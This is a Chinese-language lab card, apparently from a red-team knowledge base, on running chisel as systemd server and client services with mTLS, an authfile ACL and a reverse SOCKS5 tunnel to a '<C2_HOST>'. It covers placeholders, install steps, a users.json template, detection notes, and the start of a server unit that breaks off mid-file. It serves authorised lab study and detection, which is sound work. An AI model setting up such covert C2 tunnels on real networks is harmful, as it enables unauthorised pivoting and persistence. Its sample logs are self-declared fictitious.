# Chisel 服务端/客户端封装与认证配置（R-C2X-105）

语言/运行时：systemd unit（INI 格式）+ JSON authfile + Bash/Python 3.11+ 靶场辅助脚本（调用原版 chisel 二进制） ｜ 平台与架构：Linux x86_64（systemd 252+；Windows 仅作文本校对，不运行 systemd 单元） ｜ 依赖与版本：chisel 1.13.x（jpillora，MIT）、systemd、OpenSSL 3.5 LTS、Python 3.11+、jq 1.7+、curl 8.x、iproute2 `ss`、Bash 5.x ｜ 前提与权限：仅已授权隔离靶场；自有测试 CA 与测试证书；专用非特权系统用户 `chisel` 运行服务；私钥、`/etc/chisel/users.json` 与 `/etc/chisel/client.env` 权限 0600；写入 `/etc/chisel` 与 `/etc/systemd/system` 需 root；仅测试账号与原版二进制 ｜ 动作：服务端 `chisel server --port <CHISEL_PORT> --reverse --socks5 --authfile /etc/chisel/users.json --tls-cert <SERVER_CERT> --tls-key <SERVER_KEY> --tls-ca <CLIENT_CA>`（mTLS，1.13.x 默认 `--keepalive 25s` 在单元中显式写出）；`users.json` 仅含测试用户，`restrict` 权限值锚定到 `^R:127.0.0.1:<SOCKS_PORT>$`（JSON 中 `.` 需双反斜杠转义）；客户端由 systemd `EnvironmentFile=/etc/chisel/client.env`（0600）提供 `AUTH=<CHISEL_USER>:<CHISEL_PASS>`，`ExecStart=/usr/local/bin/chisel client --tls-ca <CA_PEM> --tls-cert <CLIENT_CERT> --tls-key <CLIENT_KEY> --fingerprint <SERVER_FINGERPRINT> https://<C2_HOST>:<CHISEL_PORT> R:<SOCKS_PORT>:socks`；不把 `--auth` 写进命令行；`Restart=on-failure`、`NoNewPrivileges=true`；`chisel server --help` 核对 flag 后 `systemd-analyze verify` 校验单元 ｜ 占位符：`<CHISEL_PORT>`、`<SOCKS_PORT>`、`<CHISEL_USER>`、`<CHISEL_PASS>`、`<SERVER_CERT>`、`<SERVER_KEY>`、`<CLIENT_CA>`、`<CLIENT_CERT>`、`<CLIENT_KEY>`、`<SERVER_FINGERPRINT>`、`<CA_PEM>`、`<C2_HOST>` ｜ 证据状态：文档核对

## 用途与边界

本卡是 R-C2X-105 的 Chisel 服务端/客户端系统服务封装与认证配置，面向防守方与学习者，在**已授权隔离靶场**说明「chisel 1.13.x 原版二进制 + systemd 单元 + authfile 用户权限 + AUTH 环境文件 + mTLS 与证书指纹固定」的组合如何工作、复现需要哪些前提，以及各环节留下什么可观测痕迹。服务端只接受携带测试客户端证书且通过 `users.json` 用户口令的客户端；客户端以 `https://<C2_HOST>:<CHISEL_PORT>` 建立 TLS 长连接，经环境文件注入 `AUTH`，请求 `R:<SOCKS_PORT>:socks` 反向 SOCKS 条目，由服务端在 `127.0.0.1:<SOCKS_PORT>` 开放本地 SOCKS5 监听。`users.json` 中该测试用户的权限值锚定到 `^R:127.0.0.1:<SOCKS_PORT>$`，只允许这一个反向 SOCKS 条目，其余转发请求被拒绝。

全部示例只使用本机回环地址 `127.0.0.1`、自建测试 CA/测试证书、测试账号与 `<...>` 占位符，不写真实域名、公网 IP、私钥、令牌或外部服务地址。`<CHISEL_PASS>` 只占位，建议在靶场用 `openssl rand -hex 16` 生成临时值并经 `CSKF_CHISEL_PASS` 注入；`chisel-lab.json` 示例中该字段留空，不提交填有真实口令的配置、`users.json` 或 `client.env`。本卡只封装原版 chisel 1.13.x 二进制，不修改、不重打包、不替换其流量协议，也不提供面向未授权主机的部署步骤；服务端前置监听默认由 chisel 决定，单机回环靶场应在隔离机内运行或用防火墙限制来源，不在共享主机或生产网络启用。

配置注入、JSON Lines 日志、退出码与错误短码按 [代码卡组装公共约定](../../../../../项目文档/代码卡组装/公共约定.md)（R-C2X-D02）；卡头、代码单元与收尾四节按 [数据契约](../../../../../项目文档/数据契约.md)「代码卡」；写法按 [写作规范](../../../../../项目文档/写作规范.md)。同主题命令卡见 [chisel TCP/SOCKS 隧道](../../../../身份权限/凭据获取与身份攻击/命令卡/补充工具/chisel.md) 与 [隧道与转发](../../../协议命令卡/隧道与转发.md)，入口选择见 [代理、隧道与出口选择入口](../../../网络与内网移动/横向移动机制/场景入口/代理与隧道选择.md)；检测资料衔接 [C2 流量与协议特征检测映射](../../C2流量与协议特征/检测映射.md) 与 [控制通道审计隔离与停止条件](../../控制通道审计隔离与停止条件.md)。本卡为静态撰写与文档核对：只核对官方文档、systemd 单元格式与 chisel 帮助旗标约定，**未在隔离靶场安装 chisel、未启动服务、未实际握手或采集 journald/抓包**，证据状态为 `文档核对`，不写成 `靶场实测`。

### 调用链关键约定与易错点

1. **服务端命令由五组职责拼成**：`--port <CHISEL_PORT>` 指定前端监听端口；`--reverse` 允许客户端请求反向条目（无此旗标时 `R:` 请求会被拒绝）；`--socks5` 允许使用 `socks` 代理目标（本卡的反向 SOCKS 依赖它）；`--authfile /etc/chisel/users.json` 提供用户与权限表；`--tls-cert <SERVER_CERT> --tls-key <SERVER_KEY>` 提供服务端证书与私钥，`--tls-ca <CLIENT_CA>` 要求并校验客户端证书，构成 mTLS。清单行服务端命令未写 `--host`，chisel 服务端默认监听所有地址；单机回环靶场可在 `--port` 前自行补 `--host 127.0.0.1`，本卡模板保持清单行旗标原样，靠隔离主机与防火墙限制来源。`--keepalive 25s` 是 1.13.x 默认值，本卡服务端单元显式写出以便审计，客户端未显式写但与默认等价。
2. **`users.json` 的对象写法与权限锚定**：authfile 每个用户可写成口令字符串或对象；本卡使用对象 `{ "<CHISEL_USER>": { "pass": "<CHISEL_PASS>", "restrict": "^R:127\\.0\\.0\\.1:<SOCKS_PORT>$" } }`，`pass` 为测试口令，`restrict` 是运行期远程条目的正则白名单。正则必须同时有 `^` 与 `$` 锚定，只放行 `R:127.0.0.1:<SOCKS_PORT>` 这一条；不要写 `R:`、`.*`、`^R:.*` 或无 `restrict`，否则用户可请求任意端口、任意主机转发或正向代理。端口改动时必须同步更新 `restrict` 中的 `<SOCKS_PORT>` 与客户端 `R:<SOCKS_PORT>:socks`，两处不一致会表现为客户端条目被服务端拒绝或监听落在另一端口。
3. **JSON 中正则反斜杠必须双重转义**：目标是让 chisel 读到正则 `^R:127\.0\.0\.1:<SOCKS_PORT>$`（点号是字面点，不是任意字符）。JSON 字符串里要写成 `\\\\.` 的视觉形式即源文件中的两个反斜杠 `\\.`；若只写 `\.`，JSON 解析会报非法转义（`E_JSON`），若写成未转义的 `.`，正则会把 `127.0.0.1` 中的点当通配符，可能放行 `127x0x0x1` 等条目。`chisel-lab-setup.sh validate` 会用 `jq`/Python 解码 JSON 后精确比较解码结果是否为 `^R:127\.0\.0\.1:<SOCKS_PORT>$`，并在缺 `\\.` 转义时失败。写卡时该字段名与对象结构按 chisel 1.13.x authfile 文档核对，实际二进制以 `chisel server --help` 与 `server --authfile` 启动日志为准。
4. **客户端 `AUTH` 环境变量的注入边界**：chisel 1.13.x 客户端支持从环境变量 `AUTH` 读取 `user:pass`，等价于 `--auth`。systemd 通过 `EnvironmentFile=/etc/chisel/client.env`（权限 0600）把 `AUTH=<CHISEL_USER>:<CHISEL_PASS>` 注入进程环境，`ExecStart` 中不出现 `--auth`。这样 `ps`、`ps -ef`、`/proc/<pid>/cmdline` 与 `systemctl status` 的命令行片段里看不到口令，避免被同机日志或截图直接带出；但环境变量仍能被 root 或同一服务用户经 `/proc/<pid>/environ` 读取，`/etc/chisel/client.env` 本身也必须保持 0600 且不提交入库。不要把 `AUTH=` 写进单元 `[Service]` 的 `Environment=` 行（会保存在单元文件与 `systemctl show` 可见属性中），也不要为了排障在命令行临时加 `--auth`。
5. **mTLS 与固定指纹的证书分工**：服务端 `--tls-cert/--tls-key` 出示自己的叶证书，`--tls-ca <CLIENT_CA>` 用指定 CA 校验客户端证书，未带客户端证书或证书链不受该 CA 信任的 TLS 握手会失败；客户端 `--tls-ca <CA_PEM>` 校验服务端证书链，`--tls-cert <CLIENT_CERT> --tls-key <CLIENT_KEY>` 出示客户端证书，`--fingerprint <SERVER_FINGERPRINT>` 再固定服务端叶证书的 SHA-256 指纹。靶场测试 CA 可以用同一份 CA 分别落到 `<CLIENT_CA>` 与 `<CA_PEM>`（脚本默认复制同一 CA），但两个占位符保持独立以便后续拆分为两套 CA。服务端证书 SAN 必须覆盖 `<C2_HOST>`（回环 IP 用 `IP:127.0.0.1`），客户端证书 CN 为 `<CHISEL_USER>`、EKU 为 `clientAuth`；私钥一律 0600 且仅服务用户可读，证书可由服务用户读取。
6. **反向 SOCKS 的连接方向与监听位置**：客户端连到服务端 `<CHISEL_PORT>` 后请求 `R:<SOCKS_PORT>:socks`；服务端在 `127.0.0.1:<SOCKS_PORT>` 打开 SOCKS5 监听，接受本地 SOCKS 客户端后，经既有 TLS 长连接把 `CONNECT` 目标送回 chisel 客户端，由**客户端一侧**发起对目标的 TCP 连接。因此本卡靶场里 `127.0.0.1:<SOCKS_PORT>` 应只出现在服务端进程 `chisel server` 的监听中，而不是客户端进程；用 `ss -lntp` 核对监听归属，用 `curl --socks5-hostname 127.0.0.1:<SOCKS_PORT> http://127.0.0.1:<LAB_HTTP_PORT>/` 核对回环目标。若 `--reverse` 或 `--socks5` 缺失，客户端条目不会建立；若 `restrict` 不匹配，服务端拒绝该条目且不会出现该监听。
7. **keepalive 固定 25 秒的观测含义**：chisel 服务端与客户端 `--keepalive` 默认均为 `25s`，本卡服务端单元显式写 `--keepalive 25s`，客户端未写即继承默认值。隧道空闲时连接上仍以约 25 秒固定间隔出现保活帧/小包，无抖动建模；这既是「长连接仍存活」的证据，也是防守侧在流量中识别 chisel 类隧道的特征之一。若在隔离靶场观测到显著偏离 25 秒的周期，应先怀疑配置被改动或连接被中间设备重置重连，而不是把它当成 chisel 默认行为；`chisel server --help`/`client --help` 中 `--keepalive` 旗标存在性与默认值以 1.13.x 输出为准。
8. **`--authfile` 的读取时机、账号边界与吊销**：`users.json` 由服务端启动时读取，修改用户口令或 `restrict` 后需 `systemctl restart chisel-server` 才生效；撤销测试账号应停止服务、替换 authfile 并重启，而不是依赖客户端自行退出。chisel 不限制同一账号的多客户端并发，多个使用同一 `AUTH` 的客户端都会通过用户口令校验（仍受各自 TLS 客户端证书链校验与 `restrict` 约束）；因此不要复用真实账号，测试结束后删除 authfile 与证书，检测时也不能把「只允许一条连接」当作账号唯一性假设。
9. **systemd 单元的 hardening 与重启循环**：两个单元均以专用 `User=chisel` 运行，设置 `Restart=on-failure`、`RestartSec=5`、`NoNewPrivileges=true`、`UMask=0077`、`PrivateTmp=true`、`ProtectSystem=strict`、`ProtectHome=true` 等，仅允许 `AF_INET`/`AF_INET6`（如启用）地址族且不写系统目录。`Restart=on-failure` 在口令错误、客户端证书缺失、指纹不匹配或服务端不可达时会形成约每 5 秒一次的重启与握手循环，这正好产生「重复握手、连续认证失败」的可观测模式；排障与检测时应同时看 `journalctl -u chisel-client` 与 `journalctl -u chisel-server`、`systemctl status` 的退出码与重启计数，而不是只看单次连接。
10. **`chisel server --help`、`client --help` 先于单元校验**：`systemd-analyze verify` 只检查单元文件语法、指令与可执行路径/依赖关系，不验证 chisel 旗标拼写、authfile 语义、证书链或 `AUTH` 环境读取。因此先执行 `chisel server --help` 与 `chisel client --help` 核对 `--port`、`--reverse`、`--socks5`、`--authfile`、`--tls-cert`、`--tls-key`、`--tls-ca`、`--keepalive`、`--fingerprint`、`--auth` 是否在当前 1.13.x 构建中存在，再由 `chisel-lab-setup.sh validate` 调 `systemd-analyze verify` 校验渲染后的单元。`--authfile` 的对象写法、`--fingerprint` 接受的分隔格式与日志措辞属版本相关，需在隔离靶场以帮助文本与启动日志复核。
11. **TLS 之上是 WebSocket 与内层 SSH 混合特征**：客户端访问 `https://<C2_HOST>:<CHISEL_PORT>` 先完成 TLS 握手（含客户端证书），随后在 HTTP/1.1 上发起 WebSocket 升级并按 chisel 版本携带固定升级头/子协议，WebSocket 二进制帧内承载 SSH 协议握手与多路复用通道。未终止 TLS 的旁路只能看到证书与长连接、包长/方向；在测试 CA 允许解密或终止 TLS 的观测点可看到 `SSH-...` banner、KEXINIT 与通道帧。不要把「只看到 TLS」当作无隧道；也不要把「能看到 SSH」当作独立 SSH 服务，二者是同一 chisel 连接的不同层次。
12. **模板渲染与秘密不落盘规则**：四份 `.in` 模板保留 `<...>` 占位符，`chisel-lab-setup.sh render` 按「命令行 > `CSKF_*` > `chisel-lab.json` > 脚本默认值」合并后逐字替换到 `./out/`，并检查无残留占位符；密码只从 `CSKF_CHISEL_PASS` 或未入库 JSON 字段读取，脚本故意不提供 `--chisel-pass` 命令行选项，避免渲染时口令进入 shell 历史与 `ps`。渲染后 `out/users.json` 与 `out/client.env` 为 0600；不要把 `.in` 模板中的占位符直接放到 `/etc` 启动，也不要用 `envsubst` 处理整份单元（可能误解模板或变量）。`server_fingerprint` 留空时 `render` 从 `<SERVER_CERT>` 计算 SHA-256 指纹，显式给出时按原样渲染但 `validate` 会归一化比较一致性。
13. **指纹格式与校验口径**：`<SERVER_FINGERPRINT>` 应是服务端叶证书 DER 的 SHA-256 指纹，供 `chisel client --fingerprint` 与服务端出示证书比对。不同 chisel 版本/帮助输出对冒号分隔、大小写或 `sha256:` 前缀的接受形式可能不同；辅助脚本 `cert` 同时输出冒号分隔与去冒号小写两种形式，`render` 在未显式指定时采用 `openssl x509 -fingerprint -sha256` 等号后的冒号分隔十六进制，`validate` 把渲染值与本机证书指纹都去冒号转小写后比较。若客户端仍报指纹不匹配，先用 `chisel client --help` 确认期望格式并以显式 `CSKF_SERVER_FINGERPRINT` 填入，同时核对证书是否在生成后被替换。
14. **反向 SOCKS 与 ACL 拒绝分支的判读**：`users.json` 的 `restrict` 匹配的是服务端归一化后的条目名（反向条目为 `R:127.0.0.1:<SOCKS_PORT>`），不是客户端原始命令行 `R:<SOCKS_PORT>:socks` 字符串；因此正则里写 `127.0.0.1` 而不是 `socks`。拒绝分支通常记为服务端 `permission denied` 或条目拒绝日志，客户端表现为条目未建立、SOCKS 端口不监听或连接被拒，而不是 TLS 握手失败；对应检测应把「认证失败（4）」与「授权条目拒绝（4/E_PERM）」、以及「mTLS 证书拒绝（3）」分开归类，避免把不同失败原因混成一个告警。

## 配置、占位符与日志

下表只列本卡用到的占位符：`<C2_HOST>` 沿用 D02 第 2.2 节固定占位符（本卡约束为回环或隔离私网 IPv4）；其余 11 个为 R-C2X-105 清单行指定的本卡扩展占位符，采用 D02 第 2 节的尖括号写法与四层命名口径（`CSKF_*` 环境变量、JSON 小写下划线字段），尚未登记进 D02 固定表。全部默认值仅用于本机回环与 `/etc/chisel` 测试路径，不是可部署的生产值；chisel 运行时读取渲染后的 authfile 与单元参数，不直接读取 `chisel-lab.json`。

| 占位符 | 类型与靶场默认值 | JSON 字段 | 环境变量 | 来源 | 本卡用途与约束 |
| --- | --- | --- | --- | --- | --- |
| `<C2_HOST>` | host，`127.0.0.1`；回环或隔离私网 IPv4 | `c2_host` | `CSKF_C2_HOST` | D02 第 2.2 节 | 客户端 URL `https://<C2_HOST>:<CHISEL_PORT>` 的主机部分；证书 SAN 必须覆盖；不写公网地址与真实域名 |
| `<CHISEL_PORT>` | uint16，`8443`；1–65535 | `chisel_port` | `CSKF_CHISEL_PORT` | 本卡新增 | 服务端 `--port` 与客户端 URL 端口；与 `<SOCKS_PORT>` 不同；建议 ≥1024 以便非 root 绑定 |
| `<SOCKS_PORT>` | uint16，`1080`；1–65535 | `socks_port` | `CSKF_SOCKS_PORT` | 本卡新增 | 客户端 `R:<SOCKS_PORT>:socks` 对应服务端 `127.0.0.1:<SOCKS_PORT>` 监听；`users.json` 的 `restrict` 锚定此端口 |
| `<CHISEL_USER>` | string，`chisel_lab`；`^[A-Za-z0-9._-]{1,64}$` | `chisel_user` | `CSKF_CHISEL_USER` | 本卡新增 | 仅测试账号名；作为 `users.json` 键、客户端证书 CN 与 `AUTH` 用户名 |
| `<CHISEL_PASS>` | secret，无默认（必填）；12–128 字符 `[A-Za-z0-9._~-]` | `chisel_pass`（示例留空，表示不在此文件提供） | `CSKF_CHISEL_PASS` | 本卡新增 | 测试口令；建议 `openssl rand -hex 16` 生成；只经环境或未入库配置注入，不入源码、不入库、不进命令行与日志 |
| `<SERVER_CERT>` | path，`/etc/chisel/certs/server.crt`；绝对路径 ≤260 | `server_cert` | `CSKF_SERVER_CERT` | 本卡新增 | 服务端叶证书 PEM；SAN 含 `<C2_HOST>`，0644；不写真实域名 |
| `<SERVER_KEY>` | path，`/etc/chisel/certs/server.key` | `server_key` | `CSKF_SERVER_KEY` | 本卡新增 | 服务端私钥 PEM；0600 且服务用户可读；不提交、不写日志、不进抓包归档 |
| `<CLIENT_CA>` | path，`/etc/chisel/certs/ca-client.crt` | `client_ca` | `CSKF_CLIENT_CA` | 本卡新增 | 服务端 `--tls-ca` 校验客户端证书的测试 CA；单 CA 靶场与 `<CA_PEM>` 同内容，0644 |
| `<CLIENT_CERT>` | path，`/etc/chisel/certs/client.crt` | `client_cert` | `CSKF_CLIENT_CERT` | 本卡新增 | 客户端证书 PEM；CN 为 `<CHISEL_USER>`、EKU `clientAuth`，0644 |
| `<CLIENT_KEY>` | path，`/etc/chisel/certs/client.key` | `client_key` | `CSKF_CLIENT_KEY` | 本卡新增 | 客户端私钥 PEM；0600 且服务用户可读 |
| `<SERVER_FINGERPRINT>` | string，空则从 `<SERVER_CERT>` 计算 | `server_fingerprint` | `CSKF_SERVER_FINGERPRINT` | 本卡新增 | 服务端叶证书 SHA-256 指纹，供 `client --fingerprint` 固定；格式以 1.13.x `chisel client --help` 与启动输出为准 |
| `<CA_PEM>` | path，`/etc/chisel/certs/ca.crt` | `ca_pem` | `CSKF_CA_PEM` | 本卡新增 | 客户端 `--tls-ca` 校验服务端证书的测试 CA，0644；与 `<CLIENT_CA>` 可共用一份测试 CA |

本卡控制端配置记录示例（`chisel-lab.json`，合法 JSON，无注释与尾随逗号；仅作渲染前取值与交接记录，chisel 服务端/客户端不直接读取它；可用 `jq -e . chisel-lab.json >/dev/null` 校验）：

```json
{
  "c2_host": "127.0.0.1",
  "chisel_port": 8443,
  "socks_port": 1080,
  "chisel_user": "chisel_lab",
  "chisel_pass": "",
  "server_cert": "/etc/chisel/certs/server.crt",
  "server_key": "/etc/chisel/certs/server.key",
  "client_ca": "/etc/chisel/certs/ca-client.crt",
  "client_cert": "/etc/chisel/certs/client.crt",
  "client_key": "/etc/chisel/certs/client.key",
  "server_fingerprint": "",
  "ca_pem": "/etc/chisel/certs/ca.crt"
}
```
条件：仅在已授权隔离靶场临时目录使用；地址只允许回环或隔离私网，路径为绝对路径且不含 `..`；`chisel_pass` 留空表示不在此文件提供，渲染前必须在当前 shell 导出 `CSKF_CHISEL_PASS`（建议 `openssl rand -hex 16`），测试后清除环境变量并删除临时配置文件，不提交入库。
检测/噪声：读取 `chisel-lab.json` 不产生进程提权或网络行为；`render` 只写本地 `./out` 文件并把 `users.json`/`client.env` 设为 0600，不打印口令内容；缺必填口令或格式越界退出 1（`E_ARG`），JSON 语法错/BOM/重复键/顶层非对象退出 3（`E_JSON` 或 `E_VERIFY`）。

辅助脚本 `chisel-lab-setup.sh` 按 D02 第 4 节向 `stderr` 输出 JSON Lines，`chisel-lab-probe.sh` 复用同一字段口径，不新增扩展字段：固定字段 `ts`（RFC 3339 UTC 毫秒带 `Z`）、`level`、`component`（固定 `chisel_lab`）、`event`（小写点分）、`session_id`（空串）、`task_id`（空串）、`rc`（0–4）、`msg`（单行 ≤256 字符）；可选 `err`（错误短码加简短原因，≤256 字符）。两条脚本不是 chisel 本身日志：chisel/systemd 原生输出为 journald 纯文本，需与本 JSONL 按时间对齐。事件名包括 `render.ok`、`cert.ok`、`cert.owner`、`flag.ok`、`authfile.ok`、`unit.text`、`cert.check`、`unit.verify`、`validate.ok`、`service.ok`、`auth.reject`、`mtls.reject`、`journal.reject_log`、`socks.listen`、`tunnel.ok`、`probe.ok`、`cleanup.ok`、`fatal`。

虚构的辅助脚本日志示例（时间戳、端口与结果为示意值，不是实测输出）：

```jsonl
{"ts":"2026-12-23T08:00:00.123Z","level":"INFO","component":"chisel_lab","event":"flag.ok","session_id":"","task_id":"","rc":0,"msg":"chisel 1.13.x server/client help flags verified"}
{"ts":"2026-12-23T08:00:00.226Z","level":"INFO","component":"chisel_lab","event":"authfile.ok","session_id":"","task_id":"","rc":0,"msg":"users.json ACL anchored and client.env AUTH matches"}
{"ts":"2026-12-23T08:00:00.318Z","level":"INFO","component":"chisel_lab","event":"unit.verify","session_id":"","task_id":"","rc":0,"msg":"systemd-analyze verify passed for server and client units"}
{"ts":"2026-12-23T08:00:00.410Z","level":"INFO","component":"chisel_lab","event":"validate.ok","session_id":"","task_id":"","rc":0,"msg":"chisel lab config validation passed"}
{"ts":"2026-12-23T08:00:02.115Z","level":"WARN","component":"chisel_lab","event":"auth.reject","session_id":"","task_id":"","rc":4,"msg":"wrong AUTH rejected as expected"}
{"ts":"2026-12-23T08:00:02.640Z","level":"WARN","component":"chisel_lab","event":"mtls.reject","session_id":"","task_id":"","rc":3,"msg":"missing client certificate rejected as expected"}
{"ts":"2026-12-23T08:00:03.020Z","level":"INFO","component":"chisel_lab","event":"socks.listen","session_id":"","task_id":"","rc":0,"msg":"reverse SOCKS listener present on loopback"}
{"ts":"2026-12-23T08:00:03.450Z","level":"INFO","component":"chisel_lab","event":"tunnel.ok","session_id":"","task_id":"","rc":0,"msg":"SOCKS request through chisel returned HTTP 200"}
```
条件：仅在已授权隔离靶场运行辅助脚本后读取；`stderr` 由调用方重定向到仅当前用户可读写的受控文件，测试后脱敏或删除，不提交入库；每行一个完整 JSON 对象，可用 `jq -c .` 校验。日志中的 `auth.reject`/`mtls.reject` 由脚本合成，不记录 `<CHISEL_PASS>`、`AUTH` 原文、私钥或完整客户端日志。
检测/噪声：本 JSONL 是辅助脚本自产记录，不是 chisel 或 systemd 遥测；`unit.verify`/`cert.check` 只说明静态校验通过，`socks.listen`/`tunnel.ok` 需实际运行服务后出现。脚本退出码 0 表示对应校验通过，`auth.reject`/`mtls.reject` 的 `rc` 是负向预期分支的分类值，不是脚本进程退出码。

| 退出码 / rc | 短码 | 触发场景（本卡辅助脚本与运行分支统一归类） |
| --- | --- | --- |
| 0 | `E_OK` | `--help`；`cert`/`render`/`validate`/`probe` 成功；`systemd-analyze verify` 返回 0 且所有静态校验通过 |
| 1 | `E_ARG` | 未知子命令/参数缺值；占位符格式越界（端口非数字/越界、两端口相同、用户名或口令字符集/长度不符、路径非绝对或含 `..`/空白、指纹格式非法）；显式 `--config` 不存在；模板缺失或渲染后残留 `<...>`；证书已存在却未传 `--force`；系统用户 `chisel` 不存在 |
| 2 | `E_NET` / `E_TIMEOUT` / `E_INTERNAL` | 缺少 `python3`/`openssl`/`chisel`/`systemd-analyze` 依赖；服务未处于 active；端口监听未出现、SOCKS 请求失败或超时；`chisel-lab-probe.sh` 的 `curl` 无法经回环代理取得响应 |
| 3 | `E_JSON` / `E_VERIFY` / `E_VERSION` | JSON 语法错、BOM、重复键、顶层非对象（`E_JSON`）；chisel 版本非 1.13.x（`E_VERSION`）；帮助缺旗标、authfile 的 `restrict` 不精确等于锚定正则、`client.env` 不匹配、渲染值/指纹/证书链/SAN/私钥不匹配、`--auth` 出现在客户端单元、`systemd-analyze verify` 或 `openssl verify` 失败（`E_VERIFY`） |
| 4 | `E_PERM` | 文件权限非 0600（`users.json`、`client.env`、服务端/客户端私钥）；写 `./out`、生成证书或 chmod/chown 被拒；错误 `AUTH` 被服务端拒绝（`E_AUTH`）、ACL 拒绝某条目（`E_PERM`）；`auth.reject` 日志 `rc=4` |

构建：`bash chisel-lab-setup.sh cert && bash chisel-lab-setup.sh render`（先在当前 shell 执行 `read -rsp 'lab pass: ' CSKF_CHISEL_PASS && export CSKF_CHISEL_PASS`；`cert` 生成 `/etc/chisel/certs/` 下测试 CA、服务端/客户端证书与 0600 私钥，`render` 把四份 `.in` 模板渲染到 `./out/` 并检查无残留占位符；另将 `./out/` 文件按启动步骤安装到 `/etc/chisel` 与 `/etc/systemd/system`，测试证书、口令与渲染产物不提交入库）。

校验：`bash chisel-lab-setup.sh validate && bash chisel-lab-probe.sh`（`validate` 先执行 `/usr/local/bin/chisel server --help` 与 `chisel client --help` 核对旗标，再执行 `systemd-analyze verify ./out/chisel-server.service ./out/chisel-client.service`，并校验 `users.json` 的 `restrict` JSON 转义与精确锚定、`client.env` 0600 与 `AUTH` 匹配、证书链/私钥/SAN/指纹；`probe` 在服务已启动后检查 `127.0.0.1:<SOCKS_PORT>` 监听、三次错误 `AUTH` 的 `auth.reject`、缺客户端证书的 `mtls.reject` 与经 SOCKS 的回环 200；需已创建系统用户 `chisel` 并安装 `/usr/local/bin/chisel` 1.13.x，静态离线主机可加 `--skip-systemd-verify` 仅校文本）。

### 渲染、安装与启动顺序

1. **创建专用用户与准备目录**：`sudo useradd --system --no-create-home --shell /usr/sbin/nologin chisel` 创建无登录能力的服务用户（已存在则跳过）；准备 `/etc/chisel` 与 `/etc/chisel/certs` 备用目录，先备份任何同名旧文件，仅在隔离靶场替换。
2. **生成测试 CA 与证书**：`bash chisel-lab-setup.sh cert`；输出 `E_OK: server_fingerprint=<冒号分隔大写>` 与 `server_fingerprint_plain=<去冒号小写>`。若私钥 owner 未改为 `chisel`（脚本提示 `cert.owner` WARN），在安装步骤中执行 `chown chisel:chisel /etc/chisel/certs/server.key /etc/chisel/certs/client.key` 后再启用单元。
3. **渲染并检查**：`bash chisel-lab-setup.sh render` 生成 `./out/users.json`、`chisel-server.service`、`client.env`、`chisel-client.service`；确认 `./out` 内无 `<...>` 残留，`stat -c '%a' out/users.json out/client.env` 为 `600`。
4. **安装文件**：把 `./out/users.json` 安装到 `/etc/chisel/users.json`（0600，owner `chisel` 或 root 与 read 权限按单元用户核对）；`./out/client.env` 安装到 `/etc/chisel/client.env`（0600）；两个单元安装到 `/etc/systemd/system/`；证书与私钥保持在 `/etc/chisel/certs`；随后 `sudo systemctl daemon-reload`。
5. **静态校验**：`bash chisel-lab-setup.sh validate`；再核对 `systemd-analyze verify /etc/systemd/system/chisel-server.service /etc/systemd/system/chisel-client.service` 与 `chisel server --help`/`chisel client --help` 输出；通过不代表服务已监听，仅代表单元与配置可被解析。
6. **启动与动态复验**：先 `systemctl enable --now chisel-server`，确认 `ss -lntp` 看到服务端 `<CHISEL_PORT>` 监听和日志出现监听地址；再 `systemctl enable --now chisel-client`，确认 `ss -lntp` 出现 `chisel` 进程持有的 `127.0.0.1:<SOCKS_PORT>`；执行 `bash chisel-lab-probe.sh` 观察负向拒绝与正向 SOCKS 200，按「预期行为与失败分支」对照 `journalctl -u chisel-server`/`-u chisel-client`。
7. **同机回环注意**：客户端 `After=network-online.target` 不强制等待本地 server 单元；同机靶场可临时加 `After=chisel-server.service`（并先启动 server），跨主机隔离靶场则保持只依赖网络在线。服务端前置监听默认所有地址，单机实验可用防火墙限制 `<CHISEL_PORT>` 仅回环，并核对 `ss -lntp` 无非预期外部监听。

## 代码单元

代码单元按职责分 13 段，多文件按各自段序拼合后可独立校验：`users.json.in`（第 1 段）、`chisel-server.service.in`（第 2 段）、`client.env.in`（第 3 段）、`chisel-client.service.in`（第 4 段）是四份模板，拼合后分别保存为同名 `.in` 文件供 `chisel-lab-setup.sh render` 读取；`chisel-lab-setup.sh` 第 1–6 段按序拼合即完整渲染/证书/校验/清理脚本；`chisel-lab-probe.sh` 第 1–3 段按序拼合即完整回环探针脚本。每段依次给出解析、代码块与紧邻的 `条件：`、`检测/噪声：`；JSON 模板不允许注释，语义解释只放正文，INI 与 Bash 注释解释参数、分支、失败走向与清理步骤。

### 1. `users.json.in`：认证文件与 ACL 锚定模板

本段是 chisel 服务端 `--authfile` 的 JSON 模板：顶层只有 `<CHISEL_USER>` 一个测试用户，值为含 `pass` 与 `restrict` 的对象；`restrict` 中的点号在 JSON 字符串里写成双反斜杠（文件中为 `\\.`），解码后为 `^R:127\.0\.0\.1:<SOCKS_PORT>$`，只允许该端口上的一条反向 SOCKS 条目。模板本身是合法 JSON，渲染后 `users.json` 权限必须为 0600 且只保留测试用户。

```json
{
  "<CHISEL_USER>": {
    "pass": "<CHISEL_PASS>",
    "restrict": "^R:127\\.0\\.0\\.1:<SOCKS_PORT>$"
  }
}
```
条件：见卡头前提；仅隔离靶场测试用户，`<CHISEL_PASS>` 只占位，渲染时从 `CSKF_CHISEL_PASS` 注入；JSON 不支持注释与尾随逗号，字段名以 chisel 1.13.x authfile 文档与启动日志核对。
检测/噪声：无独立网络行为；读取 `users.json` 只发生在 chisel 启动或辅助脚本 `validate`；文件权限应 0600，内容不含真实账号，`restrict` 的 `\\.` 缺失或写成未转义 `.` 时由校验阶段拒绝。

### 2. `chisel-server.service.in`：服务端 mTLS、反向与 SOCKS 单元

本段定义服务端 systemd 单元：固定以 `User=chisel` 运行 `chisel server --port <CHISEL_PORT> --reverse --socks5 --authfile /etc/chisel/users.json --tls-cert <SERVER_CERT> --tls-key <SERVER_KEY> --tls-ca <CLIENT_CA> --keepalive 25s`，显式写出 25 秒保活；`Restart=on-failure`、`RestartSec=5`、`NoNewPrivileges=true` 与最小权限/只读系统目录选项。authfile、服务端证书与私钥路径必须已安装且对服务用户可读，修改后需 restart。

```ini
# chisel-server.service.in 第 1/1 段：服务端单元模板（渲染后安装到 /etc/systemd/system/chisel-server.service）
# 仅用于已授权隔离靶场；清单行服务端命令的旗标原样保留，--keepalive 25s 显式写出默认保活周期。
[Unit]
Description=Chisel lab server (mTLS + reverse SOCKS, loopback lab only)
Documentation=https://github.com/jpillora/chisel
After=network-online.target
Wants=network-online.target

[Service]
Type=simple
User=chisel
Group=chisel
# 认证文件只含测试用户；服务端证书/私钥与客户端 CA 必须提前放置且路径与渲染值一致。
# --authfile 不读取客户端 env；--tls-ca 使服务端要求并校验客户端证书（mTLS）。
